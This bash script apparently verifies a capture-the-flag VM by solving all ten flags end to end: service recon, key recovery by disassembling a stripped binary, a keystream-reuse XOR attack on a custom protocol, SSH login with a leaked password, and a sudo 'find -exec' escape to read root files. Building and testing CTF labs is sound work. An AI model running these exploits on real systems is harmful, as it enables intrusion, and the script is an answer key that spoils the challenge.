#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, so any
# NAT/port quirks of this particular qemu test rig never matter --
# what's tested is the same thing a real player would reach once this
# is exported and imported with real (bridged/host-only) networking.
#
# The key-extraction step (flag 4) genuinely reverses the compiled,
# stripped binary with objdump -d/-s on the HOST (after scp'ing the
# binary off the guest) -- not just trusting the known source values --
# so this script doubles as a build sanity check that nothing about
# the key/iv layout silently changed.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2215
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
SVC_PASSWORD="Nonce-Reuse-9@"
export FLAG_PREFIX="${FLAG_PREFIX:-HLC}"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'ironveil-master-beacon:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flags 1,3: Beacon protocol recon + STATUS (guest loopback via python3) =="
RECON_OUT=$(SSH "python3 - <<'PYEOF'
import socket

def recv_all(sock, timeout=1.0):
    sock.settimeout(timeout)
    data=b''
    try:
        while True:
            c=sock.recv(4096)
            if not c: break
            data+=c
    except socket.timeout:
        pass
    return data

s = socket.create_connection(('127.0.0.1', 7424))
print(recv_all(s).decode(errors='replace'))

s.sendall(b'STATUS\n')
print(recv_all(s).decode(errors='replace'))
s.close()
PYEOF
")
F1=$(echo "$RECON_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 1p)
F3=$(echo "$RECON_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 2p)
check 1 "$F1"
check 3 "$F3"

echo "== Flag 2: strings on the compiled binary, no protocol interaction needed =="
F2=$(SSH "strings /opt/beacond" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 2 "$F2"

echo "== Flag 4: real key extraction -- scp the compiled/stripped binary off"
echo "   the guest and reverse it with objdump -d/-s on the host, then submit"
echo "   the recovered key to the live DIAG command =="
SCRATCH=$(mktemp -d)
scp -i "$KEY" -P "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null \
  "$HOST:/opt/beacond" "$SCRATCH/beacond" >/dev/null
EXTRACTED=$(python3 ../scripts/extract_key_iv.py "$SCRATCH/beacond")
echo "$EXTRACTED"
REAL_KEY=$(echo "$EXTRACTED" | grep '^KEY:' | awk '{print $2}')
rm -rf "$SCRATCH"

F4=$(SSH "python3 - <<PYEOF
import socket
s = socket.create_connection(('127.0.0.1', 7424))
s.settimeout(1.0)
try:
    while True:
        c = s.recv(4096)
        if not c: break
except socket.timeout:
    pass
s.sendall(b'DIAG $REAL_KEY\n')
import time; time.sleep(0.3)
print(s.recv(4096).decode(errors='replace'))
PYEOF
" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 4 "$F4"

echo "== Flag 5: real keystream-reuse exploit -- FETCH the secret ciphertext,"
echo "   RELAY a known plaintext of the same length under the same (key, nonce)"
echo "   pair, XOR to recover the keystream, then XOR again to recover the"
echo "   secret plaintext. No key or IV value used in this step. =="
F5=$(SSH "python3 - <<'PYEOF'
import socket

def recv_all(sock, timeout=1.0):
    sock.settimeout(timeout)
    data=b''
    try:
        while True:
            c=sock.recv(4096)
            if not c: break
            data+=c
    except socket.timeout:
        pass
    return data

s = socket.create_connection(('127.0.0.1', 7424))
recv_all(s)  # banner

s.sendall(b'FETCH\n')
fetch_resp = recv_all(s).decode(errors='replace')
ct_hex = [l.split(': ')[1] for l in fetch_resp.splitlines() if l.startswith('ciphertext:')][0]
seclen = int([l.split(': ')[1] for l in fetch_resp.splitlines() if l.startswith('len:')][0])
ct = bytes.fromhex(ct_hex)

known_pt = b'A' * seclen
s.sendall(b'RELAY ' + known_pt + b'\n')
relay_resp = recv_all(s).decode(errors='replace')
relay_ct = bytes.fromhex([l.split(': ')[1] for l in relay_resp.splitlines() if l.startswith('ciphertext:')][0])

keystream = bytes(a ^ b for a, b in zip(relay_ct, known_pt))
recovered = bytes(a ^ b for a, b in zip(ct, keystream))
print(recovered.decode(errors='replace'))
s.close()
PYEOF
" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 5 "$F5"

echo "== Flag 6-7: SSH foothold with the credential leaked by the recovered plaintext =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F6=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_beacon@localhost cat user.txt")
check 6 "$F6"
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_beacon@localhost cat notes.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 7 "$F7"

echo "== Flag 8: root-only log, read via the 'find' GTFOBins escape =="
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_beacon@localhost \"sudo find /var/log/beacon_ops.log -exec cat {} +\"" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 8 "$F8"

echo "== Flag 9-10: the same 'find' escape, reading root's own files =="
ROOT_OUT=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_beacon@localhost \"sudo find /root/audit_notes.txt /root/root.txt -exec cat {} +\"")
F9=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 1p)
F10=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 2p)
check 9 "$F9"
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
